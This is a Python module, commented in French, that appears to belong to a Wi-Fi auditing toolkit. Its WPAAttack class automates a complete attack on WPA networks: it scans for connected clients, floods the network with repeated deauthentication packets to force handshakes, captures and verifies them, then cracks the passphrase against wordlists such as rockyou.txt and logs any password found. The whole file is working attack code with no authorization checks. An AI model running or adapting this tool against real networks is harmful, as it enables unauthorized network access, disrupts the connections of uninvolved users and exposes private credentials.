import subprocess
import time
import os
import re
import threading
from config.settings import Config
from core.utils.monitor_mode import MonitorMode
from core.utils.logger import AuditLogger

class WPAAttack:
    def __init__(self, interface="wlan0"):
        self.interface = interface
        self.monitor = MonitorMode(interface)
        self.logger = AuditLogger()
        self.handshake_captured = False
        # AJOUT: Système d'historique détaillé des logs
        self.logs = []
        
    # AJOUT: Méthodes de logging détaillé
    def log(self, message):
        """Ajouter un message aux logs avec formatage propre"""
        self.logs.append(message)
        print(f"🔐 [WPA] {message}")

    def log_section(self, title):
        """Créer une section distincte"""
        separator = "=" * 60
        self.log(f"\n{separator}")
        self.log(f"🎯 {title}")
        self.log(separator)

    def log_step(self, step_num, title, details=None):
        """Log une étape numérotée"""
        self.log(f"\n📍 ÉTAPE {step_num}: {title}")
        if details:
            for detail in details:
                self.log(f"   {detail}")

    def log_info(self, label, value):
        """Log une information clé-valeur"""
        self.log(f"   📊 {label}: {value}")

    def log_success(self, message):
        """Log un succès"""
        self.log(f"✅ {message}")

    def log_warning(self, message):
        """Log un avertissement"""
        self.log(f"⚠️ {message}")

    def log_command(self, command):
        """Log une commande exécutée"""
        if isinstance(command, list):
            command = ' '.join(command)
        self.log(f"   💻 Commande: {command}")

    def log_progress(self, current, total, additional_info=""):
        """Log progression avec barre détaillée"""
        percentage = (current / total) * 100
        bar_length = 25
        filled_length = int(bar_length * percentage // 100)
        bar = "█" * filled_length + "░" * (bar_length - filled_length)
        self.log(f"   📊 [{bar}] {percentage:.1f}% ({current:,}/{total:,}) {additional_info}")

    def scan_for_clients(self, target_bssid, duration=30):
        """Scanne et détecte les clients connectés au réseau cible"""
        try:
            logs = []
            # MODIFIÉ: Utiliser le système de log détaillé
            self.log(f"🔍 Scan des clients connectés à {target_bssid}...")
            logs.append(f"[*] Scan des clients connectés à {target_bssid}...")
            
            # Fichier temporaire pour le scan
            scan_file = f"/tmp/client_scan_{int(time.time())}"
            
            scan_cmd = [
                "sudo", Config.TOOLS['airodump-ng'],
                "--bssid", target_bssid,
                "--write", scan_file,
                "--output-format", "csv",
                Config.MONITOR_INTERFACE
            ]
            
            # AJOUT: Log de la commande
            self.log_command(scan_cmd)
            
            process = subprocess.Popen(scan_cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            time.sleep(duration)
            process.terminate()
            
            # Analyser le fichier CSV pour trouver les clients
            clients = []
            csv_file = f"{scan_file}-01.csv"
            
            if os.path.exists(csv_file):
                self.log("📄 Analyse du fichier CSV de capture...")
                with open(csv_file, 'r') as f:
                    content = f.read()
                    lines = content.split('\n')
                    
                    station_section = False
                    for line in lines:
                        if "Station MAC" in line:
                            station_section = True
                            continue
                        
                        if station_section and line.strip():
                            parts = line.split(',')
                            if len(parts) >= 6:
                                client_mac = parts[0].strip()
                                client_bssid = parts[5].strip()
                                if client_bssid.upper() == target_bssid.upper():
                                    clients.append(client_mac)
                
                # Nettoyer le fichier temporaire
                try:
                    os.remove(csv_file)
                    os.remove(f"{scan_file}-01.kismet.csv")
                    os.remove(f"{scan_file}-01.kismet.netxml")
                except:
                    pass
            
            if clients:
                self.log_success(f"{len(clients)} client(s) détecté(s): {', '.join(clients)}")
                logs.append(f"[+] {len(clients)} client(s) détecté(s): {', '.join(clients)}")
                return clients, logs
            else:
                self.log_warning("Aucun client détecté")
                logs.append("[-] Aucun client détecté")
                return [], logs
                
        except Exception as e:
            error_msg = f"Erreur scan clients: {e}"
            self.log(f"❌ {error_msg}")
            logs = [f"[-] {error_msg}"]
            return [], logs

    def get_network_essid(self, target_bssid):
        """Récupère l'ESSID du réseau cible"""
        try:
            self.log("🔍 Récupération de l'ESSID du réseau cible...")
            
            # Scan rapide pour récupérer l'ESSID
            scan_file = f"/tmp/essid_scan_{int(time.time())}"
            
            scan_cmd = [
                "sudo", Config.TOOLS['airodump-ng'],
                "--write-interval", "3",
                "--write", scan_file,
                "--output-format", "csv",
                Config.MONITOR_INTERFACE
            ]
            
            self.log_command(scan_cmd)
            
            process = subprocess.Popen(scan_cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            time.sleep(20)  # Scanner 20 secondes
            process.terminate()
            
            csv_file = f"{scan_file}-01.csv"
            essid = None
            
            if os.path.exists(csv_file):
                self.log("📄 Analyse du fichier de scan pour l'ESSID...")
                with open(csv_file, 'r', encoding='utf-8', errors='ignore') as f:
                    content = f.read()
                    lines = content.split('\n')
                    
                    for line in lines:
                        if target_bssid.upper() in line.upper():
                            parts = line.split(',')
                            if len(parts) >= 14:
                                essid_candidate = parts[13].strip()
                                if essid_candidate and essid_candidate != ' ':
                                    essid = essid_candidate
                                    break
                
                # Nettoyer les fichiers temporaires
                try:
                    os.remove(csv_file)
                    for ext in ['.kismet.csv', '.kismet.netxml', '.log']:
                        try:
                            os.remove(f"{scan_file}-01{ext}")
                        except:
                            pass
                except:
                    pass
            
            if essid:
                self.log_success(f"ESSID trouvé: {essid}")
            else:
                self.log_warning("ESSID non trouvé")
            
            return essid
            
        except Exception as e:
            self.log(f"❌ Erreur récupération ESSID: {e}")
            print(f"[!] Erreur récupération ESSID: {e}")
            return None

    def monitor_handshake_realtime(self, cap_file, target_bssid, duration=180):
        """Monitore en temps réel la capture du handshake"""
        def check_handshake():
            start_time = time.time()
            while time.time() - start_time < duration and not self.handshake_captured:
                time.sleep(5)  # Vérifier toutes les 5 secondes
                
                # Vérifier si le fichier .cap contient un handshake
                possible_files = [
                    f"{cap_file}-01.cap",
                    f"{cap_file}.cap"
                ]
                
                for file_path in possible_files:
                    if os.path.exists(file_path) and os.path.getsize(file_path) > 5000:
                        if self.verify_handshake_quick(file_path):
                            self.handshake_captured = True
                            self.log_success("HANDSHAKE DÉTECTÉ EN TEMPS RÉEL!")
                            print(f"[+] HANDSHAKE DÉTECTÉ EN TEMPS RÉEL!")
                            return
        
        # Lancer le monitoring dans un thread séparé
        monitor_thread = threading.Thread(target=check_handshake)
        monitor_thread.daemon = True
        monitor_thread.start()
        return monitor_thread

    def verify_handshake_quick(self, cap_file):
        """Vérification rapide du handshake"""
        try:
            # Utiliser tshark pour une vérification plus rapide
            verify_cmd = [
                "tshark", "-r", cap_file, 
                "-Y", "eapol", 
                "-c", "4"  # Chercher jusqu'à 4 paquets EAPOL
            ]
            
            result = subprocess.run(verify_cmd, capture_output=True, text=True, timeout=15)
            eapol_count = len([line for line in result.stdout.split('\n') if 'EAPOL' in line and line.strip()])
            return eapol_count >= 2  # Au moins 2 messages EAPOL
        except:
            # Fallback avec aircrack-ng si tshark n'est pas disponible
            try:
                verify_cmd = ["sudo", Config.TOOLS['aircrack-ng'], "-c", cap_file]
                result = subprocess.run(verify_cmd, capture_output=True, text=True, timeout=15)
                return "1 handshake" in result.stdout or "handshakes" in result.stdout
            except:
                return False

    def aggressive_deauth(self, target_bssid, clients=None, duration=180):
        """Déauthentification agressive et répétée pour forcer la reconnexion"""
        def deauth_loop():
            rounds = 0
            max_rounds = duration // 25  # Déauth toutes les 25 secondes
            
            while rounds < max_rounds and not self.handshake_captured:
                rounds += 1
                
                # Déauth globale plus modérée
                global_deauth_cmd = [
                    "sudo", Config.TOOLS['aireplay-ng'],
                    "--deauth", "30",  # Moins agressif
                    "-a", target_bssid,
                    Config.MONITOR_INTERFACE
                ]
                
                try:
                    subprocess.run(global_deauth_cmd, timeout=15, capture_output=True)
                    self.log(f"📡 Déauth globale #{rounds} envoyée")
                    print(f"[*] Déauth globale #{rounds} envoyée")
                except:
                    pass
                
                # Déauth ciblée si on a des clients
                if clients:
                    for client in clients:
                        client_deauth_cmd = [
                            "sudo", Config.TOOLS['aireplay-ng'],
                            "--deauth", "20",
                            "-a", target_bssid,
                            "-c", client,
                            Config.MONITOR_INTERFACE
                        ]
                        
                        try:
                            subprocess.run(client_deauth_cmd, timeout=10, capture_output=True)
                            self.log(f"🎯 Déauth ciblée sur {client}")
                            print(f"[*] Déauth ciblée sur {client}")
                        except:
                            continue
                
                # Attendre avant la prochaine vague
                if not self.handshake_captured:
                    time.sleep(25)
        
        # Lancer les déauths dans un thread séparé
        deauth_thread = threading.Thread(target=deauth_loop)
        deauth_thread.daemon = True
        deauth_thread.start()
        return deauth_thread

    def detect_channel(self, target_bssid):
        """Détection améliorée du canal"""
        try:
            self.log("📡 Détection du canal du réseau cible...")
            
            # Scan rapide pour détecter le canal
            scan_cmd = [
                "sudo", Config.TOOLS['airodump-ng'],
                "--write-interval", "2",
                "-w", "/tmp/channel_detect",
                "--output-format", "csv",
                Config.MONITOR_INTERFACE
            ]
            
            self.log_command(scan_cmd)
            
            process = subprocess.Popen(scan_cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            time.sleep(15)  # Scanner plus longtemps
            process.terminate()
            
            csv_file = "/tmp/channel_detect-01.csv"
            if os.path.exists(csv_file):
                with open(csv_file, 'r') as f:
                    for line in f:
                        if target_bssid.upper() in line.upper():
                            parts = line.split(',')
                            if len(parts) > 3:
                                channel = parts[3].strip()
                                if channel.isdigit():
                                    self.log_success(f"Canal détecté: {channel}")
                                    try:
                                        os.remove(csv_file)
                                    except:
                                        pass
                                    return channel
                
                try:
                    os.remove(csv_file)
                except:
                    pass
            
            self.log_warning("Canal non détecté, utilisation du canal par défaut")
            return None
        except:
            return None

    def verify_handshake_thorough(self, cap_file, target_bssid, essid=None):
        """Vérification approfondie du handshake"""
        try:
            self.log("🔍 Vérification approfondie du handshake...")
            
            # Méthode 1: tshark avec filtre BSSID
            if essid:
                tshark_cmd = [
                    "tshark", "-r", cap_file, 
                    "-Y", f"eapol and wlan.bssid == {target_bssid.lower()}"
                ]
            else:
                tshark_cmd = [
                    "tshark", "-r", cap_file, 
                    "-Y", "eapol"
                ]
            
            self.log_command(tshark_cmd)
            
            result = subprocess.run(tshark_cmd, capture_output=True, text=True, timeout=20)
            if result.returncode == 0:
                eapol_lines = [line for line in result.stdout.split('\n') if 'EAPOL' in line and line.strip()]
                if len(eapol_lines) >= 2:  # Au moins 2 messages EAPOL pour un handshake complet
                    self.log_success(f"Handshake valide trouvé via tshark ({len(eapol_lines)} paquets EAPOL)")
                    return True
        except:
            pass
        
        # Méthode 2: aircrack-ng avec ESSID si disponible
        try:
            if essid:
                verify_cmd = ["sudo", Config.TOOLS['aircrack-ng'], "-e", essid, cap_file]
            else:
                verify_cmd = ["sudo", Config.TOOLS['aircrack-ng'], cap_file]
            
            self.log_command(verify_cmd)
            
            result = subprocess.run(verify_cmd, capture_output=True, text=True, timeout=30)
            
            # Vérifier si handshake détecté
            if "1 handshake" in result.stdout or "handshakes" in result.stdout:
                self.log_success("Handshake valide confirmé via aircrack-ng")
                return True
                
            # Vérifier le nombre de handshakes détectés
            handshake_match = re.search(r'(\d+)\s+handshake', result.stdout)
            if handshake_match and int(handshake_match.group(1)) > 0:
                self.log_success(f"Handshake valide trouvé ({handshake_match.group(1)} handshake(s))")
                return True
                
        except:
            pass
        
        self.log_warning("Aucun handshake valide détecté")
        return False

    def capture_handshake_aggressive(self, target_bssid, target_client=None, duration=300):
        """Capture handshake avec stratégie agressive et monitoring temps réel"""
        try:
            logs = []
            self.handshake_captured = False
            
            # AJOUT: Utilisation du système de log détaillé
            self.log_section("CAPTURE HANDSHAKE AGRESSIVE")
            self.log_info("Cible BSSID", target_bssid)
            self.log_info("Durée maximale", f"{duration}s")
            self.log_info("Mode", "Ciblé" if target_client else "Agressif")
            
            logs.append(f"[*] === CAPTURE HANDSHAKE AGRESSIVE ===")
            logs.append(f"[*] Cible: {target_bssid}")
            logs.append(f"[*] Durée maximale: {duration}s")
            
            # Étape 0: Récupérer l'ESSID
            self.log_step(0, "RÉCUPÉRATION DE L'ESSID")
            logs.append("[*] ÉTAPE 0: Récupération de l'ESSID")
            essid = self.get_network_essid(target_bssid)
            if essid:
                self.log_success(f"ESSID trouvé: {essid}")
                logs.append(f"[+] ESSID trouvé: {essid}")
            else:
                self.log_warning("ESSID non trouvé - continuons sans")
                logs.append("[!] ESSID non trouvé - continuons sans")
            
            # Étape 1: Scanner les clients connectés
            self.log_step(1, "DÉTECTION DES CLIENTS CONNECTÉS")
            logs.append("[*] ÉTAPE 1: Détection des clients connectés")
            clients, client_logs = self.scan_for_clients(target_bssid, 20)
            logs.extend(client_logs)
            
            # Fichier de capture unique
            capture_file = os.path.join(Config.CAPTURES_DIR, f"aggressive_wpa_{int(time.time())}")
            self.log_info("Fichier capture", os.path.basename(capture_file))
            logs.append(f"[*] Fichier capture: {os.path.basename(capture_file)}")
            
            # Détection du canal
            channel = self.detect_channel(target_bssid) or "6"
            self.log_info("Canal", channel)
            logs.append(f"[*] Canal: {channel}")
            
            # Étape 2: Lancer airodump-ng
            self.log_step(2, "DÉMARRAGE DE LA CAPTURE")
            logs.append("[*] ÉTAPE 2: Démarrage de la capture")
            airodump_cmd = [
                "sudo", Config.TOOLS['airodump-ng'],
                "--bssid", target_bssid,
                "--channel", channel,
                "--write", capture_file,
                "--write-interval", "2",  # Écrire plus fréquemment
                "--output-format", "cap",
                Config.MONITOR_INTERFACE
            ]
            
            self.log_command(airodump_cmd)
            
            airodump_process = subprocess.Popen(airodump_cmd, stdout=subprocess.PIPE, 
                                              stderr=subprocess.STDOUT, universal_newlines=True)
            
            # Étape 3: Attendre que airodump se lance
            self.log("⏱️ Initialisation airodump-ng (20s)...")
            logs.append("[*] Initialisation airodump-ng (20s)...")
            time.sleep(20)  # Plus long pour stabiliser
            
            # Étape 4: Démarrer le monitoring temps réel
            self.log_step(3, "MONITORING TEMPS RÉEL DU HANDSHAKE")
            logs.append("[*] ÉTAPE 3: Monitoring temps réel du handshake")
            monitor_thread = self.monitor_handshake_realtime(capture_file, target_bssid, duration)
            
            # Étape 5: Démarrer les déauths agressives
            self.log_step(4, "DÉAUTHENTIFICATIONS AGRESSIVES")
            logs.append("[*] ÉTAPE 4: Déauthentifications agressives")
            if clients:
                self.log_info("Mode", f"Ciblé sur {len(clients)} client(s)")
                logs.append(f"[*] Mode ciblé sur {len(clients)} client(s)")
            else:
                self.log_info("Mode", "Global (tous les clients)")
                logs.append("[*] Mode global (tous les clients)")
            
            deauth_thread = self.aggressive_deauth(target_bssid, clients, duration - 40)
            
            # Étape 6: Attendre la capture ou timeout
            start_time = time.time()
            self.log(f"⏳ Attente capture handshake (max {duration}s)...")
            logs.append(f"[*] Attente capture handshake (max {duration}s)...")
            
            while time.time() - start_time < duration:
                if self.handshake_captured:
                    self.log_success("*** HANDSHAKE CAPTURÉ EN TEMPS RÉEL ! ***")
                    logs.append("[+] *** HANDSHAKE CAPTURÉ EN TEMPS RÉEL ! ***")
                    break
                
                # Status toutes les 30 secondes
                elapsed = int(time.time() - start_time)
                if elapsed % 30 == 0 and elapsed > 0:
                    progress_msg = f"Capture en cours... {elapsed}s/{duration}s"
                    self.log(f"⏱️ {progress_msg}")
                    logs.append(f"[*] {progress_msg}")
                
                time.sleep(5)
            
            # Arrêter airodump-ng
            airodump_process.terminate()
            time.sleep(3)
            
            # Vérification finale des fichiers
            self.log_step(5, "VÉRIFICATION DES FICHIERS DE CAPTURE")
            cap_files = [
                f"{capture_file}-01.cap",
                f"{capture_file}.cap",
                f"{capture_file}-02.cap"
            ]
            
            best_file = None
            best_size = 0
            
            for cap_file in cap_files:
                if os.path.exists(cap_file):
                    size = os.path.getsize(cap_file)
                    self.log_info("Fichier trouvé", f"{os.path.basename(cap_file)} ({size} bytes)")
                    logs.append(f"[*] Fichier trouvé: {os.path.basename(cap_file)} ({size} bytes)")
                    
                    if size > best_size:
                        best_file = cap_file
                        best_size = size
            
            if best_file and best_size > 1000:
                # Vérification finale du handshake
                logs.append("[*] ÉTAPE 5: Vérification finale du handshake")
                if self.verify_handshake_thorough(best_file, target_bssid, essid):
                    self.log_success(f"*** HANDSHAKE CONFIRMÉ DANS {os.path.basename(best_file)} ***")
                    self.log_info("Taille", f"{best_size} bytes")
                    logs.append(f"[+] *** HANDSHAKE CONFIRMÉ DANS {os.path.basename(best_file)} ***")
                    logs.append(f"[+] Taille: {best_size} bytes")
                    return True, logs, best_file, essid
                else:
                    self.log_warning("Fichier créé mais handshake invalide")
                    logs.append("[-] Fichier créé mais handshake invalide")
            
            self.log("❌ *** ÉCHEC CAPTURE HANDSHAKE ***")
            logs.append("[-] *** ÉCHEC CAPTURE HANDSHAKE ***")
            return False, logs, None, essid
            
        except Exception as e:
            error_msg = f"Erreur capture agressive: {e}"
            self.log(f"❌ {error_msg}")
            logs.append(f"[-] {error_msg}")
            return False, logs, None, None

    def crack_handshake(self, cap_file, wordlist_path, essid=None):
        """Crack handshake avec aircrack-ng - version corrigée avec ESSID"""
        try:
            logs = []
            
            # AJOUT: Utilisation du système de log détaillé
            self.log_section("CRACKING DU HANDSHAKE WPA")
            self.log_info("Wordlist", os.path.basename(wordlist_path))
            self.log_info("Fichier handshake", os.path.basename(cap_file))
            
            logs.append(f"[*] Démarrage du crack WPA avec {os.path.basename(wordlist_path)}")
            logs.append(f"[*] Fichier handshake: {os.path.basename(cap_file)}")
            
            if essid:
                self.log_info("ESSID cible", essid)
                logs.append(f"[*] ESSID cible: {essid}")
            
            # Vérifier que la wordlist existe et n'est pas vide
            if not os.path.exists(wordlist_path):
                error_msg = f"Wordlist non trouvée: {wordlist_path}"
                self.log(f"❌ {error_msg}")
                logs.append(f"[-] {error_msg}")
                return False, logs, None
            
            wordlist_size = os.path.getsize(wordlist_path)
            if wordlist_size == 0:
                error_msg = "Wordlist vide"
                self.log(f"❌ {error_msg}")
                logs.append(f"[-] {error_msg}")
                return False, logs, None
            
            self.log_info("Taille wordlist", f"{wordlist_size} bytes")
            logs.append(f"[*] Taille wordlist: {wordlist_size} bytes")
            
            # Compter le nombre de mots dans la wordlist
            try:
                with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
                    word_count = sum(1 for line in f)
                self.log_info("Nombre de mots", f"{word_count:,}")
                logs.append(f"[*] Nombre de mots à tester: {word_count}")
            except:
                self.log_warning("Impossible de compter les mots")
                logs.append("[*] Impossible de compter les mots")
            
            # ✅ CORRECTION PRINCIPALE: Commande aircrack-ng avec ESSID
            if essid:
                crack_cmd = [
                    "sudo", Config.TOOLS['aircrack-ng'],
                    "-w", wordlist_path,
                    "-e", essid,  # ← AJOUT CRUCIAL de l'ESSID
                    "-l", "/tmp/wpa_key_found.txt",
                    cap_file
                ]
            else:
                # Fallback sans ESSID
                crack_cmd = [
                    "sudo", Config.TOOLS['aircrack-ng'],
                    "-w", wordlist_path,
                    "-l", "/tmp/wpa_key_found.txt",
                    cap_file
                ]
            
            self.log_command(crack_cmd)
            self.log("🚀 Démarrage du cracking... (peut prendre du temps)")
            logs.append(f"[DEBUG] Commande crack: {' '.join(crack_cmd)}")
            logs.append("[*] Démarrage du cracking... (peut prendre du temps)")
            
            result = subprocess.run(crack_cmd, capture_output=True, text=True, timeout=600)
            
            # Debug complet de la sortie aircrack-ng
            self.log_info("Code retour aircrack-ng", result.returncode)
            logs.append(f"[DEBUG] Code retour aircrack-ng: {result.returncode}")
            logs.append(f"[DEBUG] Sortie complète stdout:")
            for line in result.stdout.split('\n')[:20]:  # Limiter l'affichage
                if line.strip():
                    logs.append(f"[DEBUG] {line}")
            
            if result.stderr:
                logs.append(f"[DEBUG] Sortie stderr:")
                for line in result.stderr.split('\n')[:10]:
                    if line.strip():
                        logs.append(f"[DEBUG] {line}")
            
            # Méthodes multiples pour extraire le mot de passe
            password = None
            
            # ✅ AMÉLIORATION: Vérifier le code de retour 0 = succès
            if result.returncode == 0:
                self.log_success("aircrack-ng a terminé avec succès!")
                logs.append("[+] aircrack-ng a terminé avec succès!")
                
                # Méthode 1: Recherche "KEY FOUND!"
                if "KEY FOUND!" in result.stdout:
                    lines = result.stdout.split('\n')
                    for line in lines:
                        if "KEY FOUND!" in line:
                            # Pattern: KEY FOUND! [ password ]
                            match = re.search(r'KEY FOUND!\s*\[\s*([^\]]+)\s*\]', line)
                            if match:
                                password = match.group(1).strip()
                                break
                            # Pattern alternatif
                            if '[' in line and ']' in line:
                                try:
                                    password = line.split('[')[1].split(']')[0].strip()
                                    break
                                except:
                                    continue
                
                # Méthode 2: Vérifier le fichier de sortie
                if not password and os.path.exists("/tmp/wpa_key_found.txt"):
                    try:
                        with open("/tmp/wpa_key_found.txt", 'r') as f:
                            file_content = f.read().strip()
                            if file_content:
                                password = file_content
                                self.log_success("Mot de passe récupéré depuis le fichier de sortie")
                                logs.append("[+] Mot de passe récupéré depuis le fichier de sortie")
                    except:
                        pass
            
            # ✅ Si code de retour != 0, vérifier quand même les patterns
            if not password:
                # Recherche des patterns de succès même avec code de retour différent
                password_patterns = [
                    r'KEY FOUND!\s*\[\s*([^\]]+)\s*\]',
                    r'password found[:\s]+([^\s\n]+)',
                    r'key[:\s]+([^\s\n]+)',
                    r'passphrase[:\s]+([^\s\n]+)'
                ]
                for pattern in password_patterns:
                    match = re.search(pattern, result.stdout, re.IGNORECASE)
                    if match:
                        password = match.group(1).strip()
                        break
            
            if password and password != "":
                self.log_success(f"*** MOT DE PASSE TROUVÉ: {password} ***")
                self.log_info("Longueur", f"{len(password)} caractères")
                logs.append(f"[+] *** MOT DE PASSE TROUVÉ: {password} ***")
                logs.append(f"[+] Longueur: {len(password)} caractères")
                
                # Validation supplémentaire
                if len(password) >= 8:  # WPA minimum 8 caractères
                    return True, logs, password
                else:
                    self.log_warning("Mot de passe trop court pour WPA, possible erreur")
                    logs.append("[!] Mot de passe trop court pour WPA, possible erreur")
                    return False, logs, None
            else:
                # ✅ Messages d'erreur plus informatifs
                if "No networks found" in result.stdout:
                    self.log_warning("Aucun réseau trouvé dans le fichier de capture")
                    logs.append("[-] Aucun réseau trouvé dans le fichier de capture")
                elif "handshake" in result.stdout and "0 handshake" in result.stdout:
                    self.log_warning("Aucun handshake valide détecté dans le fichier")
                    logs.append("[-] Aucun handshake valide détecté dans le fichier")
                elif "An ESSID is required" in result.stdout:
                    self.log_warning("ESSID requis mais non fourni")
                    logs.append("[-] ESSID requis mais non fourni")
                else:
                    self.log_warning("Mot de passe non trouvé dans le dictionnaire")
                    logs.append("[-] Mot de passe non trouvé dans le dictionnaire")
                
                self.log("💡 Suggestions:")
                logs.append("[*] Suggestions:")
                suggestions = [
                    "Vérifiez que le mot de passe réel est dans votre wordlist",
                    "Essayez une wordlist plus complète (rockyou.txt)",
                    "Vérifiez la qualité du handshake capturé"
                ]
                if not essid:
                    suggestions.append("L'ESSID pourrait être nécessaire pour ce réseau")
                
                for suggestion in suggestions:
                    self.log(f"   • {suggestion}")
                    logs.append(f"    - {suggestion}")
                
                return False, logs, None
                
        except subprocess.TimeoutExpired:
            error_msg = "Timeout du crack - dictionnaire trop long ou processus bloqué"
            self.log(f"⏰ {error_msg}")
            logs.append(f"[-] {error_msg}")
            return False, logs, None
        except Exception as e:
            error_msg = f"Erreur crack: {e}"
            self.log(f"❌ {error_msg}")
            logs.append(f"[-] {error_msg}")
            return False, logs, None

    def wpa_attack(self, target_bssid, target_client=None, duration=300):
        """Attaque WPA complète avec toutes les améliorations"""
        try:
            # AJOUT: Réinitialiser les logs au début de l'attaque
            self.logs = []
            
            # AJOUT: Header principal avec système de log détaillé
            self.log_section("ATTAQUE WPA ENHANCED")
            self.log_info("Cible BSSID", target_bssid)
            self.log_info("Durée maximale", f"{duration}s")
            self.log_info("Mode", "Ciblé" if target_client else "Agressif")
            self.log_info("Timestamp", time.strftime("%Y-%m-%d %H:%M:%S"))
            
            logs = []
            logs.append(f"[*] === ATTAQUE WPA ENHANCED ===")
            logs.append(f"[*] Cible: {target_bssid}")
            logs.append(f"[*] Durée max: {duration}s")
            logs.append(f"[*] Mode: {'Ciblé' if target_client else 'Agressif'}")
            
            # Étape 1: Capture handshake agressive avec récupération ESSID
            success, capture_logs, cap_file, essid = self.capture_handshake_aggressive(
                target_bssid, target_client, duration
            )
            logs.extend(capture_logs)
            
            if not success or not cap_file:
                self.log("❌ === ÉCHEC TOTAL: HANDSHAKE NON CAPTURÉ ===")
                logs.append("[-] === ÉCHEC TOTAL: HANDSHAKE NON CAPTURÉ ===")
                
                # AJOUT: Enregistrer l'échec dans l'historique
                self.logger.log_attack("WPA_ENHANCED", target_bssid, "FAILED", {
                    "reason": "Handshake non capturé",
                    "duration": duration,
                    "essid": essid or "Inconnu"
                }, self.logs)
                
                return False, self.logs
            
            # Étape 2: Crack avec wordlists multiples et ESSID
            self.log_section("CRACKING AVEC WORDLISTS MULTIPLES")
            logs.append("[*] === CRACKING AVEC WORDLISTS MULTIPLES ===")
            if essid:
                self.log_info("ESSID", essid)
                logs.append(f"[*] Utilisation de l'ESSID: {essid}")
            
            # Liste des wordlists à tester
            wordlists = [
                os.path.join(Config.WORDLISTS_DIR, "wpa_wordlist.txt"),
                "/usr/share/wordlists/rockyou.txt",
                os.path.join(Config.WORDLISTS_DIR, "common_passwords.txt"),
                os.path.join(Config.WORDLISTS_DIR, "top1000.txt")
            ]
            
            for i, wordlist in enumerate(wordlists, 1):
                if os.path.exists(wordlist):
                    self.log_step(i, f"TEST AVEC {os.path.basename(wordlist).upper()}")
                    logs.append(f"[*] Test avec {os.path.basename(wordlist)}")
                    success, crack_logs, password = self.crack_handshake(cap_file, wordlist, essid)
                    logs.extend(crack_logs)
                    
                    if success and password:
                        # AJOUT: Section de succès détaillée
                        self.log_section("=== SUCCÈS TOTAL ===")
                        self.log_success(f"PASSWORD: {password}")
                        self.log_success(f"ESSID: {essid or 'Inconnu'}")
                        self.log_success(f"WORDLIST: {os.path.basename(wordlist)}")
                        self.log_success(f"FICHIER CAPTURE: {os.path.basename(cap_file)}")
                        
                        logs.append(f"[+] === SUCCÈS TOTAL ===")
                        logs.append(f"[+] PASSWORD: {password}")
                        logs.append(f"[+] ESSID: {essid or 'Inconnu'}")
                        logs.append(f"[+] WORDLIST: {os.path.basename(wordlist)}")
                        
                        # AJOUT: Enregistrer le succès dans l'historique avec logs détaillés
                        self.logger.log_attack("WPA_ENHANCED", target_bssid, "SUCCESS", {
                            "password": password,
                            "essid": essid,
                            "wordlist": os.path.basename(wordlist),
                            "capture_file": os.path.basename(cap_file),
                            "duration": duration,
                            "client_count": len(target_client) if target_client else 0
                        }, self.logs)
                        
                        return True, self.logs
                else:
                    self.log_warning(f"Wordlist non trouvée: {os.path.basename(wordlist)}")
                    logs.append(f"[!] Wordlist non trouvée: {os.path.basename(wordlist)}")
            
            # AJOUT: Section d'échec détaillée
            self.log_section("=== ÉCHEC FINAL ===")
            self.log("❌ AUCUNE WORDLIST N'A FONCTIONNÉ")
            self.log("💡 Suggestions pour améliorer les chances de succès:")
            self.log("   • Utilisez une wordlist plus complète (rockyou.txt complet)")
            self.log("   • Vérifiez la qualité du handshake capturé")
            self.log("   • Essayez avec des wordlists spécialisées")
            self.log("   • Le mot de passe pourrait être plus complexe que prévu")
            
            logs.append("[-] === ÉCHEC: AUCUNE WORDLIST N'A FONCTIONNÉ ===")
            
            # AJOUT: Enregistrer l'échec dans l'historique
            self.logger.log_attack("WPA_ENHANCED", target_bssid, "FAILED", {
                "reason": "Mot de passe non trouvé",
                "essid": essid,
                "wordlists_tested": [os.path.basename(w) for w in wordlists if os.path.exists(w)],
                "capture_file": os.path.basename(cap_file) if cap_file else None,
                "duration": duration
            }, self.logs)
            
            return False, self.logs
            
        except Exception as e:
            error_msg = f"Erreur attaque enhanced: {e}"
            self.log(f"❌ {error_msg}")
            logs = [f"[-] {error_msg}"]
            
            # AJOUT: Enregistrer l'erreur dans l'historique
            self.logger.log_attack("WPA_ENHANCED", target_bssid, "ERROR", {
                "error": str(e),
                "duration": duration
            }, self.logs)
            
            return False, self.logs

    def cleanup_old_captures(self, max_age_hours=24):
        """Nettoie les anciens fichiers de capture"""
        try:
            current_time = time.time()
            cleaned_count = 0
            for filename in os.listdir(Config.CAPTURES_DIR):
                file_path = os.path.join(Config.CAPTURES_DIR, filename)
                if os.path.isfile(file_path):
                    file_age = current_time - os.path.getmtime(file_path)
                    if file_age > (max_age_hours * 3600):
                        os.remove(file_path)
                        cleaned_count += 1
            
            if cleaned_count > 0:
                self.log_success(f"Nettoyage terminé: {cleaned_count} fichiers supprimés")
        except Exception as e:
            self.log_warning(f"Erreur nettoyage: {e}")

    def create_test_wordlist(self):
        """Crée une wordlist de test avec des mots de passe courants"""
        try:
            self.log("📝 Création de la wordlist de test...")
            wordlist_path = os.path.join(Config.WORDLISTS_DIR, "wpa_wordlist.txt")
            
            common_passwords = [
                "password",
                "123456789",
                "12345678",
                "qwerty123",
                "admin123",
                "password123",
                "123456",
                "letmein",
                "welcome",
                "admin",
                "root",
                "toor",
                "pass",
                "test",
                "guest",
                "user",
                "1234567890",
                "azerty123",
                "motdepasse",
                "secret"
            ]
            
            with open(wordlist_path, 'w') as f:
                for pwd in common_passwords:
                    f.write(pwd + '\n')
            
            self.log_success(f"Wordlist créée: {len(common_passwords)} mots de passe")
            return True
        except Exception as e:
            self.log(f"❌ Erreur création wordlist: {e}")
            return False
